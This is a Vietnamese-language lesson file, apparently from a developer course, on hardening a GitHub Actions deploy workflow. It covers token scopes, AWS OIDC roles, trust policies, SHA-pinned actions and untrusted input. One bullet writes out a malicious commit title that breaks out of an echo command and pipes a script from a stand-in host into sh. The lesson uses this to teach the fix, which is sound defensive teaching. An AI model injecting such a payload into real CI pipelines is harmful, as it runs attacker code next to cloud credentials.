// Bản dịch tiếng Việt của lesson.source.mjs. Build: node content/tools/build-lesson.mjs <this folder> --locale vi
// Không khai báo _id; slug và estimatedTime lấy từ bài tiếng Anh.
export default ({ h2, p, bullets, code, callout, challenge }) => ({
    title: "Secret, OIDC và token đặc quyền tối thiểu",
    description:
        "Một lần review bảo mật workflow deploy web của Rice Rocket phát hiện key AWS được lưu sẵn, một token write-all, một action trên tag di động và một commit message được dán thẳng vào script shell. Bạn sẽ học năm quy tắc đứng sau các phát hiện đó - quyền của token, nhận role qua OIDC, subject trong trust policy, ghim action và input không đáng tin - rồi sửa workflow.",

    scenario: {
        role: "Lập trình viên backend tại Rice Rocket, một startup giao đồ ăn ở TP. Hồ Chí Minh",
        problem:
            "Trang tĩnh trong web/ được deploy lên S3 phía sau CloudFront từ một workflow GitHub Actions. Trước khi công ty ký với một đối tác thanh toán, một lần review bảo mật đọc workflow đó và chỉ ra bốn vấn đề. Chỉ một trong số đó cũng đủ để một key bị lộ hay một commit được soạn có chủ đích tới được bucket production.",
    },

    content: [
        h2("Bối cảnh"),
        p("Đây là `deploy-web.yml` đúng như lúc lần review tìm thấy nó. Nó chạy được: mọi lần push lên main có đụng tới `web/` đều build trang và xuất bản nó."),
        code("yaml", `
name: deploy-web
on:
  push:
    branches: [main]
    paths: ["web/**"]

permissions: write-all

jobs:
  deploy:
    runs-on: ubuntu-24.04
    defaults:
      run:
        working-directory: web
    steps:
      - uses: actions/checkout@v5
      - uses: actions/setup-node@v5
        with:
          node-version: 24
      - run: npm ci
      - run: npm run build
      - name: Log the release
        run: echo "Deploying: \${{ github.event.head_commit.message }}"
      - name: Assume the deploy role
        uses: aws-actions/configure-aws-credentials@v4
        with:
          aws-access-key-id: \${{ secrets.AWS_ACCESS_KEY_ID }}
          aws-secret-access-key: \${{ secrets.AWS_SECRET_ACCESS_KEY }}
          aws-region: ap-southeast-1
      - run: aws s3 sync dist s3://rice-rocket-web --delete
      - run: aws cloudfront create-invalidation --distribution-id E2RICEROCKET01 --paths "/*"`, ".github/workflows/deploy-web.yml"),
        bullets([
            "IAM user đứng sau `AWS_ACCESS_KEY_ID` được tạo từ hai năm trước. Key của nó không bao giờ hết hạn và còn nằm trong `~/.aws/credentials` của hai laptop.",
            "`permissions: write-all` cho phép mọi step push code, tạo release và phê duyệt pull request bằng token của job.",
            "`@v4` là một tag. Ai kiểm soát repository của action có thể dời nó sang code mới, và lần deploy tiếp theo sẽ chạy code đó ngay cạnh thông tin xác thực AWS.",
            "Một commit có tiêu đề `Fix\"; curl -s https://evil.example/x.sh | sh; echo \"` sẽ đóng dấu nháy của lệnh echo và chạy lệnh tải về trên runner.",
        ]),

        h2("Phần cốt lõi bạn cần"),
        bullets([
            "**GITHUB_TOKEN có scope.** Mỗi job nhận một token cho chính repository của nó. `permissions:` ở cấp workflow đặt scope cho mọi job; `permissions:` trên một job thay thế giá trị đó cho job ấy. Một map chỉ cấp các scope mà nó nêu tên, mọi scope khác thành `none`, nên phải liệt kê `contents: read` khi job checkout một repository private.",
            "**OIDC thay cho key lưu sẵn.** Với `id-token: write`, một job có thể xin GitHub một token đã ký, cho biết nó chạy cho repository, ref hay environment nào. `aws-actions/configure-aws-credentials` với `role-to-assume` đổi token đó lấy thông tin xác thực AWS hết hạn trong vòng một giờ. Không có gì tồn tại lâu dài được lưu trong GitHub.",
            "**Trust policy quyết định ai nhận được role.** IAM role tin tưởng `token.actions.githubusercontent.com` và kiểm tra `sub` của token. Một job dùng `environment: production` nhận `repo:rice-rocket/app:environment:production`; một lần chạy trên branch nhận `repo:rice-rocket/app:ref:refs/heads/<branch>`. Hãy khớp đúng giá trị, không bao giờ dùng `repo:rice-rocket/app:*`.",
            "**Ghim action vào một commit.** `owner/action@<40-character SHA>` luôn chạy cùng một code; một tag hay một branch có thể bị dời đi. Giữ phiên bản trong một comment (`# v4`) để người đọc và Dependabot đọc được. Các action do GitHub sở hữu (`actions/*`) thường được giữ trên tag.",
            "**Input không đáng tin không bao giờ nằm bên trong `${{ }}` trong `run:`.** Runner dán giá trị của biểu thức vào script trước khi shell nhìn thấy nó. Commit message, tiêu đề và nội dung pull request, tên branch và comment trên issue đều do người khác viết. Hãy đưa chúng vào `env:` và dùng `\"$VAR\"`: khi đó shell coi giá trị là dữ liệu.",
            "**`pull_request_target` chạy kèm secret.** Nó chạy workflow của branch đích với một token có quyền ghi và các secret của repository, kể cả với fork. Không bao giờ checkout và chạy code của pull request ở đó.",
        ]),

        h2("Áp dụng vào dự án"),
        p("Trước tiên là phía AWS: một OIDC identity provider cho `token.actions.githubusercontent.com` (audience `sts.amazonaws.com`) và một role có trust policy chỉ chấp nhận environment production của repository này:"),
        code("json", `
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Principal": { "Federated": "arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com" },
    "Action": "sts:AssumeRoleWithWebIdentity",
    "Condition": {
      "StringEquals": {
        "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
        "token.actions.githubusercontent.com:sub": "repo:rice-rocket/app:environment:production"
      }
    }
  }]
}`, "rice-rocket-web-deploy trust policy"),
        p("Permission policy của role cho phép `s3:ListBucket`, `s3:PutObject` và `s3:DeleteObject` trên `rice-rocket-web` và `cloudfront:CreateInvalidation` trên một distribution, ngoài ra không gì khác. Sau đó là workflow:"),
        code("yaml", `
name: deploy-web
on:
  push:
    branches: [main]
    paths: ["web/**"]

permissions:
  contents: read                # default for every job

jobs:
  deploy:
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    environment: production     # the OIDC sub becomes ...:environment:production
    permissions:
      contents: read
      id-token: write           # this job only may request an OIDC token
    defaults:
      run:
        working-directory: web
    steps:
      - uses: actions/checkout@v5
      - uses: actions/setup-node@v5
        with:
          node-version: 24
      - run: npm ci
      - run: npm run build
      - name: Log the release
        env:
          MESSAGE: \${{ github.event.head_commit.message }}
        run: echo "Deploying: $MESSAGE"
      - name: Assume the deploy role
        uses: aws-actions/configure-aws-credentials@e3dd6a429d7300a6a4c196c26e071d42e0343502 # v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/rice-rocket-web-deploy
          aws-region: ap-southeast-1
      - run: aws s3 sync dist s3://rice-rocket-web --delete
      - run: aws cloudfront create-invalidation --distribution-id E2RICEROCKET01 --paths "/*"`, ".github/workflows/deploy-web.yml"),
        callout("info", "SHA lấy từ đâu",
            "SHA ở trên chỉ đứng thay cho một SHA thật. Hãy chép commit của bản release mà bạn đã review từ trang releases của action (hoặc `git ls-remote https://github.com/aws-actions/configure-aws-credentials refs/tags/v4`), và thêm `package-ecosystem: github-actions` vào `.github/dependabot.yml` để các pull request cập nhật SHA và comment cùng lúc."),

        h2("Kiểm chứng"),
        code("bash", `
gh run watch                                   # the deploy run after a push to main
gh run view --log | grep -A2 'Assume the deploy role'
#   Assuming role with OIDC
#   Authenticated as assumedRoleId AROA...:GitHubActions
aws cloudtrail lookup-events \\
  --lookup-attributes AttributeKey=EventName,AttributeValue=AssumeRoleWithWebIdentity \\
  --max-results 1 --query 'Events[0].Username'
gh secret list                                 # AWS_ACCESS_KEY_ID and AWS_SECRET_ACCESS_KEY are gone
aws iam list-access-keys --user-name rice-rocket-deploy   # no keys left on the old user
actionlint .github/workflows/deploy-web.yml    # no "potentially untrusted" expression warning`, "terminal"),

        h2("Lỗi thường gặp"),
        bullets([
            "**`permissions:` của job thay thế của workflow, không cộng thêm vào.** Một job chỉ đặt `id-token: write` sẽ mất `contents: read` và step checkout của nó hỏng với \"Repository not found\" trên một repository private. Phát hiện nó trong log của step checkout; hãy liệt kê mọi scope mà job cần.",
            "**Để các key cũ còn sống.** Chuyển workflow sang OIDC không thu hồi thứ gì. Hãy xóa các secret của repository và access key của IAM user ngay trong ngày, rồi kiểm tra `aws iam list-access-keys` và `gh secret list`.",
            "**Một trust policy viết ra lúc thử nghiệm.** `repo:rice-rocket/app:*` hay một `StringLike` với `*` thường sống sót từ lần thử đầu tiên. Khi đó bất kỳ branch nào cũng có thể viết một workflow nhận role production. Hãy đọc các giá trị `sub` trong CloudTrail và chỉ khớp với environment.",
        ]),

        challenge("chal_quiz_gha_161"),
        p("Giờ hãy sửa workflow mà lần review đã chỉ ra. Trình soạn thảo chứa file đã sửa nhưng thiếu các khối chính, mỗi chỗ được đánh dấu bằng một dòng `# [ ]`: bấm vào một mảnh để điền vào một dòng, hoặc kéo nó thả vào dòng đó. Một số mảnh là phiên bản gốc có lỗ hổng. Chạy code kiểm tra scope của token, cách lấy thông tin xác thực AWS, cách commit message tới được shell, và những action nào đã được ghim."),
        challenge("chal_coding_gha_162"),
    ],
});
